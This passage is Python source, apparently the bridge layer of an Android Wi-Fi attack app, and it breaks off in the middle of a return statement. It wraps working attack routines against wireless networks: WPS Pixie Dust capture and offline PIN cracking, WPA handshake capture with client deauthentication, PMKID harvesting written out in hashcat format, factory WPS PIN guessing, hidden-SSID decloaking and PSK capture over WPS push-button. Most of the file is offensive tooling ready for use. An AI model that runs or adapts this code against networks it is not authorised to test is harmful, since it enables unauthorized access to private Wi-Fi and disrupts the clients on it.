"""Pixie Android Python Bridge.

Implements the JSON-safe contract between Kotlin and Chaquopy/wifit3.
All async USB/driver work executes on ONE dedicated persistent asyncio event-loop
thread (`pixie-py-loop`) so locks, AGC tasks, and RxReaderThread callbacks always
share the exact same running loop.
No Python exception crosses into Kotlin: all calls return a dict with ok=True/False.
"""
from __future__ import annotations

import asyncio
import inspect
import logging
import os
import threading
import time
import traceback
from typing import Any, Callable, Dict, List, Optional

logger = logging.getLogger("PIXIE_SCAN")

# This module only ever loads inside the Android app.  Tell the USB drivers to
# pick their relaxed timing profile even if Chaquopy does not export the usual
# ANDROID_* variables (some OEM builds scrub the environment).
os.environ.setdefault("PIXIE_ANDROID", "1")

# Keep the MT7601U bring-up visible in logcat: its stage messages are INFO, and
# Python's last-resort handler only emits WARNING and above, which hid the
# "Probing ASIC" / "Downloading firmware" progress during device testing.
for _log_name in ("wifit3.chips.mt7601u", "PIXIE_SCAN"):
    _log = logging.getLogger(_log_name)
    if not any(isinstance(h, logging.StreamHandler) for h in _log.handlers):
        _handler = logging.StreamHandler()
        _handler.setFormatter(logging.Formatter("%(name)s: %(message)s"))
        _log.addHandler(_handler)
    _log.setLevel(logging.INFO)
    _log.propagate = False


class _PyLoopWorker:
    """Owns a single persistent background daemon thread running an asyncio loop."""

    def __init__(self) -> None:
        self._init_lock = threading.Lock()
        self._thread: Optional[threading.Thread] = None
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._ready = threading.Event()

    def ensure_running(self) -> asyncio.AbstractEventLoop:
        with self._init_lock:
            if (
                self._loop is not None
                and not self._loop.is_closed()
                and self._thread is not None
                and self._thread.is_alive()
            ):
                return self._loop

            self._ready.clear()
            self._loop = None

            def _runner() -> None:
                loop = asyncio.new_event_loop()
                asyncio.set_event_loop(loop)
                self._loop = loop
                self._ready.set()
                try:
                    loop.run_forever()
                finally:
                    try:
                        pending = asyncio.all_tasks(loop)
                        for task in pending:
                            task.cancel()
                        if pending:
                            loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
                    except Exception:
                        pass
                    loop.close()

            self._thread = threading.Thread(
                target=_runner,
                name="pixie-py-loop",
                daemon=True,
            )
            self._thread.start()
            if not self._ready.wait(timeout=5.0) or self._loop is None:
                raise RuntimeError("Failed to start pixie-py-loop asyncio worker")
            logger.info(
                "PIXIE_SCAN: started persistent asyncio worker thread=%s loop=%s",
                self._thread.ident,
                id(self._loop),
            )
            return self._loop

    def run_coro(self, coro, timeout: Optional[float] = None):
        loop = self.ensure_running()
        if threading.current_thread() is self._thread:
            raise RuntimeError("Re-entrant run_coro on pixie-py-loop thread is forbidden")
        fut = asyncio.run_coroutine_threadsafe(coro, loop)
        try:
            return fut.result(timeout=timeout)
        except Exception:
            if not fut.done():
                fut.cancel()
            raise

    @property
    def thread_id(self) -> Optional[int]:
        return self._thread.ident if self._thread else None

    @property
    def loop_id(self) -> Optional[int]:
        return id(self._loop) if self._loop else None


_WORKER = _PyLoopWorker()
_OP_LOCK = threading.RLock()
_SCAN_CANCEL_EVENT = threading.Event()

# Global active session state (protected by _OP_LOCK)
_active_session = None
_active_session_meta: Dict[str, Any] = {}


def _safe_run(coro, timeout: Optional[float] = None):
    # Every engine call is awaited on the worker loop; a non-awaitable here would
    # otherwise surface as the opaque "a coroutine is required" from run_coro.
    if not inspect.isawaitable(coro):
        raise TypeError(
            f"Internal async error: expected a coroutine, got {type(coro).__name__}"
        )
    return _WORKER.run_coro(coro, timeout=timeout)


class _BridgeUI:
    """Collects logs and forwards to optional on_log callback and Python logger."""

    def __init__(self, callback: Optional[Callable[[str], None]] = None):
        self.callback = callback
        self.logs: List[str] = []

    def info(self, msg: str):
        self._record("INFO", msg)

    def warn(self, msg: str):
        self._record("WARN", msg)

    def ok(self, msg: str):
        self._record("OK", msg)

    def error(self, msg: str):
        self._record("ERROR", msg)

    def bad(self, msg: str):
        """CLI-compatible alias for :meth:`error`."""
        self.error(msg)

    def param(self, msg: str):
        """A protocol value dumped verbatim (E-Nonce, PKR, E-Hash...)."""
        self._record("PARAM", msg)

    def clients(self, snapshot: dict):
        """Streams an airodump-style client snapshot (MAC + RSSI) to the UI.

        These lines are deliberately *not* stored in ``logs``: they arrive every
        ~0.5 s and would bury the operation log.
        """
        if not self.callback:
            return
        try:
            import json as _json
            self.callback("[CLIENTS] " + _json.dumps(snapshot, separators=(",", ":")))
        except Exception as e:
            logger.warning("clients callback error: %s", e)

    def _record(self, level: str, msg: str):
        line = f"[{level}] {msg}"
        self.logs.append(line)
        logger.info("PIXIE_SCAN: %s", line)
        if self.callback:
            try:
                self.callback(line)
            except Exception as e:
                logger.warning("on_log callback error: %s", e)


def _redact_secrets(logs: List[str], pin: Optional[str] = None, psk: Optional[str] = None) -> List[str]:
    out = []
    for line in logs:
        clean = line
        if psk:
            clean = clean.replace(psk, "***")
        if pin:
            clean = clean.replace(pin, "********")
        out.append(clean)
    return out


def _close_active_unlocked() -> None:
    """Tear down active Python session FIRST, then wrapped libusb fd."""
    global _active_session, _active_session_meta
    _SCAN_CANCEL_EVENT.set()
    session = _active_session
    _active_session = None
    _active_session_meta = {}
    if session is not None:
        try:
            _safe_run(session.close(), timeout=5.0)
        except Exception as e:
            logger.warning("PIXIE_SCAN: session.close() error: %s", e)
    try:
        from . import libusb_fd
        libusb_fd.close_fd()
    except Exception as e:
        logger.warning("PIXIE_SCAN: libusb_fd.close_fd() error: %s", e)


def cancel_scan() -> Dict[str, Any]:
    """Signals any active scan loop to exit promptly (thread-safe, non-blocking)."""
    _SCAN_CANCEL_EVENT.set()
    return {"ok": True}


def session_status() -> Dict[str, Any]:
    """Returns diagnostic metadata about the current active Python USB session."""
    with _OP_LOCK:
        from . import libusb_fd
        return {
            "open": _active_session is not None and libusb_fd.STATE.is_open,
            "fd": libusb_fd.STATE.fd,
            "thread_id": _WORKER.thread_id,
            "loop_id": _WORKER.loop_id,
            "meta": dict(_active_session_meta),
        }


def usb_selftest(native_lib_dir: str) -> Dict[str, Any]:
    """Loads the bundled libusb and runs init/exit (no adapter needed)."""
    from . import libusb_fd

    return libusb_fd.probe(native_lib_dir)


def start(
    fd: int,
    vid: int,
    pid: int,
    native_lib_dir: str,
    override: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Brings up the USB adapter with optional driver overrides."""
    global _active_session, _active_session_meta
    with _OP_LOCK:
        _SCAN_CANCEL_EVENT.clear()
        _close_active_unlocked()
        try:
            from . import libusb_fd
            from . import firmware as _android_firmware  # noqa: F401
            import pixie.live as live
            import pixie.thirdparty as thirdparty

            thirdparty.ensure_importable()

            # Reset/apply custom firmware and forced chip env vars cleanly on every start.
            custom_fw = (override or {}).get("firmware_path")
            if custom_fw and os.path.exists(custom_fw):
                os.environ["WIFIT3_CUSTOM_FW"] = custom_fw
            else:
                os.environ.pop("WIFIT3_CUSTOM_FW", None)

            forced_chipset = (override or {}).get("chipset") if override else None
            mode = (override or {}).get("mode") if override else "AUTO"
            os.environ.pop("WIFIT3_FORCE_CHIP", None)

            logger.info(
                "PIXIE_SCAN: bridge.start fd=%s vid=0x%04x pid=0x%04x mode=%s forced=%s",
                fd,
                vid,
                pid,
                mode,
                forced_chipset,
            )

            libusb_fd.install_fd_backend(fd, vid, pid, native_lib_dir)

            from wifit3.device import manager

            claims = manager.supported_ids()
            auto_claim = claims.get((vid, pid))
            auto_chipset = auto_claim.key if auto_claim else None

            if mode == "MANUAL" and forced_chipset:
                if auto_chipset and forced_chipset.lower() != auto_chipset.lower():
                    os.environ["WIFIT3_FORCE_CHIP"] = forced_chipset.lower()

            ui = _BridgeUI()
            # mt7601u on Android may retry its first control/MCU transfers for a
            # few seconds each while the host controller settles; the old 20 s cap
            # cut that recovery short and surfaced as a timeout.
            open_timeout = 60.0 if (auto_chipset or "").lower() == "mt7601u" else 20.0
            session = _safe_run(live.open_session(ui=ui), timeout=open_timeout)
            _active_session = session
            channels = list(getattr(session.iface, "supported_channels", []) or [])
            chipset = getattr(session.iface, "chipset", None) or auto_chipset or "unknown"
            _active_session_meta = {
                "fd": fd,
                "vid": vid,
                "pid": pid,
                "adapter": session.description,
                "chipset": chipset,
                "channels": channels,
            }
            logger.info(
                "PIXIE_SCAN: adapter started (%s, chipset=%s, loop=%s)",
                session.description,
                chipset,
                _WORKER.loop_id,
            )

            return {
                "ok": True,
                "adapter": session.description,
                "chipset": chipset,
                "vid": vid,
                "pid": pid,
                "channels": channels,
                "error": None,
                "detail": None,
                "suggested": auto_chipset,
                "logs": ui.logs,
            }

        except BaseException as exc:
            tb = traceback.format_exc()
            logger.error("PIXIE_SCAN: start() failed: %s\n%s", exc, tb)
            _close_active_unlocked()
            msg = str(exc)
            error_name = "driver_mismatch" if "mismatch" in msg.lower() else "bringup_failed"
            suggested = None
            try:
                from wifit3.device import manager
                auto_claim = manager.supported_ids().get((vid, pid))
                if auto_claim:
                    suggested = auto_claim.key
            except Exception:
                pass

            return {
                "ok": False,
                "error": error_name,
                "detail": msg,
                "suggested": suggested,
                "traceback": tb,
            }


def close() -> Dict[str, Any]:
    """Closes adapter session and releases wrapped libusb FD (idempotent)."""
    with _OP_LOCK:
        try:
            _close_active_unlocked()
            return {"ok": True, "error": None}
        except BaseException as exc:
            return {"ok": False, "error": str(exc), "traceback": traceback.format_exc()}


def scan(timeout: float = 25.0, include_all: bool = True,
         on_log: Optional[Callable[[str], None]] = None) -> Dict[str, Any]:
    """Scans passively for Wi-Fi access points and returns APs plus RX diagnostics.

    ``on_log`` also receives ``[CLIENTS] {...}`` snapshots every ~0.5 s so the
    UI can show clients (MAC + RSSI) as they join networks, airodump-ng style.
    """
    global _active_session
    with _OP_LOCK:
        if _active_session is None:
            return {
                "ok": False,
                "error": "session_not_open",
                "detail": "Adapter session not open",
                "diagnostic": "session_not_open",
                "aps": [],
                "rx_frames": 0,
                "rx_bursts": 0,
                "beacon_count": 0,
                "callback_errors": 0,
                "channels": [],
                "elapsed_s": 0.0,
            }

        _SCAN_CANCEL_EVENT.clear()
        ui = _BridgeUI(callback=on_log)
        try:
            # Give coroutine timeout generous slack above passive scan window for USB tunes.
            coro_timeout = max(10.0, float(timeout) + 15.0)
            aps = _safe_run(
                _active_session.scan(
                    timeout=timeout,
                    ui=ui,
                    include_all=include_all,
                    cancel_event=_SCAN_CANCEL_EVENT,
                ),
                timeout=coro_timeout,
            )
            stats = dict(getattr(_active_session, "last_scan_stats", {}) or {})
            rx_frames = int(stats.get("raw_packets", 0) or 0)
            rx_bursts = int(stats.get("rx_bursts", 0) or 0)
            beacon_count = int(stats.get("beacon_count", 0) or 0)
            cb_errors = int(stats.get("callback_errors", 0) or 0)
            channels = list(stats.get("channels", []) or [])
            elapsed_s = float(stats.get("elapsed_s", 0.0) or 0.0)

            result_aps = []
            for ap in aps:
                result_aps.append({
                    "bssid": (ap.bssid or "").upper(),
                    "ssid": ap.ssid or "",
                    "channel": int(ap.channel or 0),
                    "rssi": int(ap.rssi if ap.rssi is not None else -100),
                    "encryption": getattr(ap, "encryption", "OPEN") or "OPEN",
                    "wps": bool(ap.wps),
                    "wps_version": getattr(ap, "version", None) or "1.0",
                    "locked": bool(getattr(ap, "locked", False)),
                    "vendor": getattr(ap, "vendor", "") or "",
                    "model": getattr(ap, "model", "") or "",
                    "clients": int(getattr(ap, "clients", 0) or 0),
                    "wpa3": bool(getattr(ap, "wpa3", False)),
                    "transition": bool(getattr(ap, "transition", False)),
                    "pmf_capable": bool(getattr(ap, "pmf_capable", False)),
                    "pmf_required": bool(getattr(ap, "pmf_required", False)),
                    "pbc_active": bool(getattr(ap, "pbc_active", False)),
                })

            if result_aps:
                diagnostic = "ok"
                detail = f"Found {len(result_aps)} APs (beacons={beacon_count}, rx_frames={rx_frames})"
            elif rx_bursts == 0 and rx_frames == 0:
                diagnostic = "zero_raw_frames"
                detail = (
                    f"Zero raw USB/802.11 frames received across {len(channels)} channel(s) "
                    f"in {elapsed_s:.1f}s"
                )
            elif beacon_count == 0:
                diagnostic = "no_valid_beacons"
                detail = (
                    f"Received {rx_bursts} RX burst(s) / {rx_frames} non-beacon frame(s) "
                    f"across {len(channels)} channel(s), but 0 valid beacons decoded "
                    f"(cb_errors={cb_errors})"
                )
            else:
                diagnostic = "scan_empty"
                detail = f"No matching APs kept (beacons={beacon_count}, include_all={include_all})"

            logger.info(
                "PIXIE_SCAN: scan complete diagnostic=%s aps=%d beacons=%d rx_frames=%d bursts=%d cb_err=%d",
                diagnostic,
                len(result_aps),
                beacon_count,
                rx_frames,
                rx_bursts,
                cb_errors,
            )

            return {
                "ok": True,
                "aps": result_aps,
                "rx_frames": rx_frames,
                "rx_bursts": rx_bursts,
                "beacon_count": beacon_count,
                "callback_errors": cb_errors,
                "channels": channels,
                "elapsed_s": elapsed_s,
                "diagnostic": diagnostic,
                "detail": detail,
                "logs": ui.logs,
                "error": None,
            }
        except BaseException as exc:
            tb = traceback.format_exc()
            logger.error("PIXIE_SCAN: scan() exception: %s\n%s", exc, tb)
            return {
                "ok": False,
                "aps": [],
                "rx_frames": 0,
                "rx_bursts": 0,
                "beacon_count": 0,
                "callback_errors": 0,
                "channels": [],
                "elapsed_s": 0.0,
                "diagnostic": "detached" if "detached" in str(exc).lower() else "scan_failed",
                "error": str(exc),
                "detail": str(exc),
                "logs": ui.logs,
                "traceback": tb,
            }


def capture(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 30.0,
    on_log: Optional[Callable[[str], None]] = None,
    channel_source: str = "scan",
) -> Dict[str, Any]:
    """Captures M1..M3 WPS exchange (no M4)."""
    global _active_session
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {"ok": False, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                return {
                    "ok": False,
                    "error": f"Unknown or invalid channel ({channel}) for {bssid}; rescan or specify channel 1-14",
                }

            logger.info(
                "PIXIE_SCAN: capture target bssid=%s channel=%d source=%s",
                bssid,
                channel,
                channel_source,
            )

            from pixie.live import AccessPoint

            target_ap = AccessPoint(
                bssid=bssid.lower(),
                ssid=ssid,
                channel=channel,
                wps=True,
            )

            ui = _BridgeUI(callback=on_log)
            ui.info(f"capture target {bssid} on channel {channel} (source: {channel_source})")
            capture_result = _safe_run(
                _active_session.capture(target_ap, timeout=timeout, ui=ui),
                timeout=max(20.0, float(timeout) + 20.0),
            )

            vals = capture_result.values()
            return {
                "ok": True,
                "pke": vals.get("pke", ""),
                "pkr": vals.get("pkr", ""),
                "e_nonce": vals.get("e_nonce", ""),
                "e_hash1": vals.get("e_hash1", ""),
                "e_hash2": vals.get("e_hash2", ""),
                "authkey": vals.get("authkey", ""),
                "enrollee_mac": vals.get("enrollee_mac", ""),
                "notes": capture_result.notes,
                "logs": ui.logs,
                "error": None,
            }
        except BaseException as exc:
            return {"ok": False, "error": str(exc), "traceback": traceback.format_exc()}


def capture_handshake(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 120.0,
    folder: str = "",
    deauth: bool = False,
    deauth_rounds: int = 3,
    max_clients: int = 3,
    max_bursts: int = 4,
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Captures one WPA 4-way handshake to a pcap file.

    Monitor RX is continuous; with ``deauth`` the same bounded client deauth burst
    that wifit3's deauth campaign uses is sent to provoke a re-handshake. Every
    transmitted frame is counted in the result.
    """
    global _active_session
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {
                    "ok": False,
                    "complete": False,
                    "valid": False,
                    "valid_pairs": 0,
                    "client_mac": "",
                    "pair": "",
                    "path": "",
                    "hc22000_path": "",
                    "frames": 0,
                    "eapol_frames": 0,
                    "messages": [],
                    "clients": 0,
                    "elapsed_s": 0.0,
                    "deauth_sent": 0,
                    "deauth_acked": 0,
                    "deauth_bursts": 0,
                    "notes": [],
                    "error": "Adapter session not open",
                }
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                return {
                    "ok": False,
                    "complete": False,
                    "valid": False,
                    "valid_pairs": 0,
                    "client_mac": "",
                    "pair": "",
                    "path": "",
                    "hc22000_path": "",
                    "frames": 0,
                    "eapol_frames": 0,
                    "messages": [],
                    "clients": 0,
                    "elapsed_s": 0.0,
                    "deauth_sent": 0,
                    "deauth_acked": 0,
                    "deauth_bursts": 0,
                    "notes": [],
                    "error": f"Unknown or invalid channel ({channel}) for {bssid}",
                }

            from pixie.live import AccessPoint

            target_ap = AccessPoint(
                bssid=bssid.lower(),
                ssid=ssid,
                channel=channel,
                wps=True,
            )

            _SCAN_CANCEL_EVENT.clear()
            ui = _BridgeUI(callback=on_log)
            logger.info(
                "PIXIE_SCAN: capture_handshake target bssid=%s channel=%d folder=%s deauth=%s",
                bssid,
                channel,
                folder,
                bool(deauth),
            )
            result = _safe_run(
                _active_session.capture_handshake(
                    target_ap,
                    timeout=float(timeout),
                    folder=folder or "",
                    ui=ui,
                    cancel_event=_SCAN_CANCEL_EVENT,
                    deauth=bool(deauth),
                    deauth_rounds=max(1, min(10, int(deauth_rounds))),
                    max_clients=max(1, min(6, int(max_clients))),
                    max_bursts=max(0, min(6, int(max_bursts))),
                ),
                timeout=max(20.0, float(timeout) + 25.0),
            )

            return {
                "ok": True,
                "complete": bool(result.complete),
                "valid": bool(getattr(result, "valid", result.complete)),
                "valid_pairs": int(getattr(result, "valid_pairs", 0) or 0),
                "client_mac": getattr(result, "client_mac", "") or "",
                "pair": getattr(result, "pair", "") or "",
                "path": result.path or "",
                "hc22000_path": getattr(result, "hc22000_path", "") or "",
                "frames": int(result.frames or 0),
                "eapol_frames": int(result.eapol_frames or 0),
                "messages": [int(m) for m in (result.messages or [])],
                "clients": int(result.clients or 0),
                "elapsed_s": float(result.elapsed_s or 0.0),
                "deauth_sent": int(result.deauth_sent or 0),
                "deauth_acked": int(result.deauth_acked or 0),
                "deauth_bursts": int(result.deauth_bursts or 0),
                "notes": list(result.notes or []),
                "logs": ui.logs,
                "error": None,
            }
        except BaseException as exc:
            tb = traceback.format_exc()
            logger.error("PIXIE_SCAN: capture_handshake() failed: %s\n%s", exc, tb)
            return {
                "ok": False,
                "complete": False,
                "valid": False,
                "valid_pairs": 0,
                "client_mac": "",
                "pair": "",
                "path": "",
                "hc22000_path": "",
                "frames": 0,
                "eapol_frames": 0,
                "messages": [],
                "clients": 0,
                "elapsed_s": 0.0,
                "deauth_sent": 0,
                "deauth_acked": 0,
                "deauth_bursts": 0,
                "notes": [],
                "error": str(exc),
                "traceback": tb,
            }


def _write_pmkid_hc22000(folder: str, bssid: str, ssid: str,
                        pmkid_hex: str, client_mac: str) -> str:
    """Write the PMKID as a hashcat ``-m 22000`` (hc22000) ``WPA*01*`` line.

    Format: ``WPA*01*PMKID*MAC_AP*MAC_STA*ESSID***`` (the three empty fields
    are ANonce, EAPOL and MESSAGEPAIR; a plain PSK PMKID is HMAC-SHA1, so the
    message-pair byte stays empty). The file is a ``.hc22000`` that hashcat
    accepts directly; no legacy ``.16800`` file is produced.
    """
    from pathlib import Path

    if not pmkid_hex:
        return ""
    base = Path(folder) if folder else Path("captures")
    try:
        base.mkdir(parents=True, exist_ok=True)
    except Exception:
        return ""
    mac_ap = (bssid or "").replace(":", "").replace("-", "").lower()
    mac_client = (client_mac or "").replace(":", "").replace("-", "").lower()
    if len(mac_ap) != 12 or len(mac_client) != 12:
        return ""
    essid = (ssid or "").encode("utf-8", errors="replace").hex()
    name = f"PMKID_{mac_ap.upper()}_{int(time.time())}.hc22000"
    path = base / name
    try:
        path.write_text(
            f"WPA*01*{pmkid_hex.lower()}*{mac_ap}*{mac_client}*{essid}***\n",
            encoding="utf-8",
        )
    except Exception:
        return ""
    return str(path)


def _write_pmkid_pcap(folder: str, hc_path: str, beacon: bytes,
                      m1_frame: bytes, m1_ts: float = 0.0) -> str:
    """Write the AP beacon and the raw M1 EAPOL frame that carried the PMKID
    into a libpcap file next to the ``.hc22000``.

    The public OnlineHashCrack endpoint only accepts capture files and extracts
    PMKID/EAPOL material server-side, so the same harvest is offered both as a
    hashcat file and as a capture. Returns ``""`` when there is not enough
    material (no beacon or no M1 frame) or the writer failed.
    """
    if not folder or not hc_path or not beacon or not m1_frame:
        return ""
    from pathlib import Path

    from wifit3.persist.pcap import write_pcap

    try:
        base = Path(folder)
        base.mkdir(parents=True, exist_ok=True)
        name = Path(hc_path).name
        if name.endswith(".hc22000"):
            name = name[:-len(".hc22000")] + ".pcap"
        else:
            name = f"PMKID_{int(time.time())}.pcap"
        path = base / name
        ts = float(m1_ts or 0.0) or time.time()
        records = [
            (bytes(beacon), max(0.0, ts - 0.05)),
            (bytes(m1_frame), ts),
        ]
        written = write_pcap(path, records)
        if not path.is_file() or path.stat().st_size <= 24 or written <= 0:
            try:
                path.unlink()
            except OSError:
                pass
            return ""
        return str(path)
    except Exception:
        return ""


def pmkid_attack(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 60.0,
    folder: str = "",
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Harvest the PMKID of one WPA2-PSK network.

    The heavy lifting stays in wifit3's ``PmkidHarvestAttack`` campaign; this
    wrapper resolves the target from the live array (which holds the parsed
    RSN/AKM element the campaign needs), runs it on the worker loop and writes
    the resulting hash to ``folder``.
    """
    global _active_session
    empty = {
        "ok": False,
        "harvested": False,
        "pmkid": "",
        "client_mac": "",
        "path": "",
        "pcap_path": "",
        "elapsed_s": 0.0,
        "attempts": 0,
        "notes": [],
        "error": "",
    }
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {**empty, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) \
                    or channel < 1 or channel > 14:
                return {
                    **empty,
                    "error": f"Unknown or invalid channel ({channel}) for {bssid}",
                }

            from pixie.live import AccessPoint

            target = AccessPoint(
                bssid=(bssid or "").lower(),
                ssid=ssid or "",
                channel=int(channel),
            )
            ui = _BridgeUI(callback=on_log)
            logger.info(
                "PIXIE_SCAN: pmkid_attack target bssid=%s channel=%d",
                bssid,
                channel,
            )
            result = _safe_run(
                _active_session.pmkid_harvest(target, timeout=float(timeout), ui=ui),
                timeout=max(30.0, float(timeout) + 45.0),
            )
            result = dict(result or {})
            raw_frame = result.pop("pmkid_raw", b"") or b""
            raw_ts = float(result.pop("pmkid_ts", 0.0) or 0.0)
            beacon = result.pop("beacon_frame", b"") or b""
            for key, value in empty.items():
                result.setdefault(key, value)
            if result.get("harvested") and result.get("pmkid"):
                hc_path = _write_pmkid_hc22000(
                    folder,
                    bssid,
                    ssid,
                    result["pmkid"],
                    result.get("client_mac", ""),
                )
                result["path"] = hc_path
                result["pcap_path"] = _write_pmkid_pcap(
                    folder, hc_path, beacon, raw_frame, raw_ts)
            result["logs"] = ui.logs
            return result
        except BaseException as exc:
            tb = traceback.format_exc()
            logger.error("PIXIE_SCAN: pmkid_attack() failed: %s\n%s", exc, tb)
            return {**empty, "error": str(exc), "traceback": tb}


def known_pins(
    bssid: str,
    ssid: str = "",
    vendor: str = "",
    model: str = "",
) -> Dict[str, Any]:
    """Ranked factory/algorithmic WPS PIN candidates for one BSSID (offline)."""
    try:
        from wifit3.campaigns.wps.wps_algos import pins_for

        pins = pins_for(bssid or "", ssid or "", vendor or "", model or "")
        return {"ok": True, "pins": list(pins[:24]), "total": len(pins), "error": ""}
    except BaseException as exc:
        logger.error("PIXIE_SCAN: known_pins() failed: %s", exc)
        return {"ok": False, "pins": [], "total": 0, "error": str(exc)}


def wps_probe(
    bssid: str,
    ssid: str,
    channel: int,
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """One active WPS M1 probe: does the AP answer a WPS association?"""
    global _active_session
    empty = {"ok": False, "detail": "", "vendor": "", "model": "", "logs": [], "error": ""}
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {**empty, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                return {**empty, "error": f"invalid channel ({channel})"}
            from pixie.live import AccessPoint

            target = AccessPoint(bssid=(bssid or "").lower(), ssid=ssid or "", channel=int(channel))
            ui = _BridgeUI(callback=on_log)
            result = _safe_run(_active_session.wps_probe(target, ui=ui), timeout=45.0)
            result = {**empty, **dict(result or {})}
            result["logs"] = ui.logs
            return result
        except BaseException as exc:
            logger.error("PIXIE_SCAN: wps_probe() failed: %s", exc)
            return {**empty, "error": str(exc)}


def decloak(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 45.0,
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Reveal a hidden AP's SSID with wifit3's DecloakCampaign."""
    global _active_session
    empty = {"ok": False, "ssid": "", "detail": "", "sent": 0, "planned": 0,
             "logs": [], "error": ""}
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {**empty, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                return {**empty, "error": f"invalid channel ({channel})"}
            from pixie.live import AccessPoint

            target = AccessPoint(bssid=(bssid or "").lower(), ssid=ssid or "", channel=int(channel))
            ui = _BridgeUI(callback=on_log)
            result = _safe_run(
                _active_session.decloak(target, timeout=float(timeout), ui=ui),
                timeout=max(30.0, float(timeout) + 30.0),
            )
            result = {**empty, **dict(result or {})}
            result["logs"] = ui.logs
            return result
        except BaseException as exc:
            logger.error("PIXIE_SCAN: decloak() failed: %s", exc)
            return {**empty, "error": str(exc)}


def pbc_capture(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 60.0,
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Opportunistic WPS Push-Button capture (PSK from M8)."""
    global _active_session
    empty = {"ok": False, "psk": "", "detail": "", "status": "", "logs": [], "error": ""}
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {**empty, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) or channel < 1 or channel > 14:
                return {**empty, "error": f"invalid channel ({channel})"}
            from pixie.live import AccessPoint

            target = AccessPoint(bssid=(bssid or "").lower(), ssid=ssid or "", channel=int(channel))
            ui = _BridgeUI(callback=on_log)
            result = _safe_run(
                _active_session.pbc_capture(target, timeout=float(timeout), ui=ui),
                timeout=max(30.0, float(timeout) + 30.0),
            )
            result = {**empty, **dict(result or {})}
            result["logs"] = ui.logs
            return result
        except BaseException as exc:
            logger.error("PIXIE_SCAN: pbc_capture() failed: %s", exc)
            return {**empty, "error": str(exc)}


def deauth_watch(
    bssid: str,
    ssid: str,
    channel: int,
    timeout: float = 20.0,
    on_log: Optional[Callable[[str], None]] = None,
) -> Dict[str, Any]:
    """Passive deauth/disassoc counter for one AP's channel (read-only)."""
    global _active_session
    empty = {"ok": False, "total": 0, "reasons": [], "logs": [], "error": ""}
    with _OP_LOCK:
        try:
            if _active_session is None:
                return {**empty, "error": "Adapter session not open"}
            if not isinstance(channel, int) or isinstance(channel, bool) \
                    or channel < 1 or channel > 14:
                return {**empty, "error": f"invalid channel ({channel})"}
            from pixie.live import AccessPoint

            target = AccessPoint(bssid=(bssid or "").lower(), ssid=ssid or "",
                                 channel=int(channel))
            ui = _BridgeUI(callback=on_log)
            result = _safe_run(
                _active_session.deauth_watch(target, timeout=float(timeout), ui=ui),
                timeout=max(15.0, float(timeout) + 20.0),
            )
            result = {**empty, **dict(result or {})}
            result["logs"] = ui.logs
            return result
        except BaseException as exc:
            logger.error("PIXIE_SCAN: deauth_watch() failed: %s", exc)
            return {**empty, "error": str(exc)}


def crack(
    values: Dict[str, str],
    engine: str = "native",
    modes: Optional[Any] = None,
    deep: bool = False,
) -> Dict[str, Any]:
    """Performs offline PixieDust calculation on captured M1/M3 parameters via pixie.wpscrack."""
    requested_engine = (engine or "native").lower()
    try:
        import pixie.util as util
        import pixie.wpscrack as wpscrack

        raw_map = dict(values or {})
        clean_vals: Dict[str, str] = {}
        for field_name in wpscrack.NATIVE_FIELDS:
            raw_val = raw_map.get(field_name)
            if raw_val is None or (isinstance(raw_val, str) and not raw_val.strip()):
                raise util.PixieError(f"validation: {field_name} is required")
            raw_hex = raw_val if isinstance(raw_val, str) else raw_val.hex()
            clean_vals[field_name] = util.validate_hex(
                raw_hex,
                field_name,
                wpscrack.NATIVE_BYTES[field_name],
            )

        mac_raw = raw_map.get("enrollee_mac") or raw_map.get("bssid")
        if mac_raw:
            mac_str = mac_raw if isinstance(mac_raw, str) else mac_raw.hex()
            if mac_str.strip():
                clean_vals["enrollee_mac"] = util.validate_hex(mac_str, "enrollee_mac", 6)

        if modes is None or (isinstance(modes, (list, tuple, set)) and len(modes) == 0) or (
            isinstance(modes, str) and not modes.strip()
        ):
            resolved_modes = wpscrack.resolve_modes(None, deep=bool(deep))
        elif isinstance(modes, str):
            resolved_modes = wpscrack.resolve_modes(modes, deep=bool(deep))
        else:
            mode_str = ",".join(str(m).strip() for m in modes)
            resolved_modes = wpscrack.resolve_modes(mode_str, deep=bool(deep))

        ui = _BridgeUI()
        outcome = wpscrack.crack(
            clean_vals,
            engine=requested_engine,
            modes=resolved_modes,
            ui=ui,
        )

        pin_str: Optional[str] = None
        if outcome.pin is not None:
            pin_str = str(outcome.pin)
        first_half_str: Optional[str] = None
        if outcome.first_half is not None:
            first_half_str = str(outcome.first_half)

        if pin_str is not None:
            return {
                "ok": True,
                "pin": pin_str,
                "first_half": None,
                "mode": outcome.mode,
                "engine": outcome.engine,
                "seconds": round(float(outcome.seconds), 3),
                "modes_tried": list(outcome.modes_tried),
                "notes": list(outcome.notes),
                "error": None,
                "engine_error": False,
            }

        return {
            "ok": False,
            "pin": None,
            "first_half": first_half_str,
            "mode": outcome.mode,
            "engine": outcome.engine,
            "seconds": round(float(outcome.seconds), 3),
